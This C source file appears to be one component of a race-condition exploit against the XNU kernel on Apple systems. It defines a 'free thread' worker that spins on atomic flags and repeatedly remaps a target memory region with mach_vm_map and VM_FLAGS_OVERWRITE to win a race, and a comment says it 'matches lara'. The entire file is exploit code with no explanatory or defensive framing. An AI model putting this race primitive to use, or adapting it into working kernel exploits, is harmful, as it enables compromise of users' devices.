#include "free_thread.h"

void* free_thread_worker(void* arg) {
    free_thread_shared_t* shared = arg;

    while (atomic_load_explicit(&shared->free_thread_start, memory_order_relaxed) == 0);

    uint64_t ft = atomic_load_explicit(&shared->free_target_sync, memory_order_relaxed);
    uint64_t ft_size = atomic_load_explicit(&shared->free_target_size_sync, memory_order_relaxed);

    while (atomic_load_explicit(&shared->go_sync, memory_order_relaxed) == 0);

    while (atomic_load_explicit(&shared->go_sync, memory_order_relaxed) != 0) {
        while (atomic_load_explicit(&shared->race_sync, memory_order_relaxed) == 0 &&
               atomic_load_explicit(&shared->go_sync, memory_order_relaxed) != 0);

        mach_port_t target_object = (mach_port_t)atomic_load_explicit(&shared->target_object_sync, memory_order_relaxed);
        mach_vm_offset_t target_object_offset = atomic_load_explicit(&shared->target_object_offset_sync, memory_order_relaxed);

        if (target_object == MACH_PORT_NULL || ft == 0 || ft_size == 0) {
            atomic_store_explicit(&shared->race_sync, 0, memory_order_relaxed);
            continue;
        }

        mach_vm_address_t target_addr = ft;
        kern_return_t kr = mach_vm_map(mach_task_self(), &target_addr, ft_size, 0, VM_FLAGS_FIXED | VM_FLAGS_OVERWRITE, target_object, target_object_offset, false, VM_PROT_DEFAULT,
                                       VM_PROT_DEFAULT, VM_INHERIT_NONE);
        if (kr != KERN_SUCCESS) {
            // transient failure, just signal and continue — matches lara
        }

        atomic_store_explicit(&shared->race_sync, 0, memory_order_relaxed);
    }

    return NULL;
}
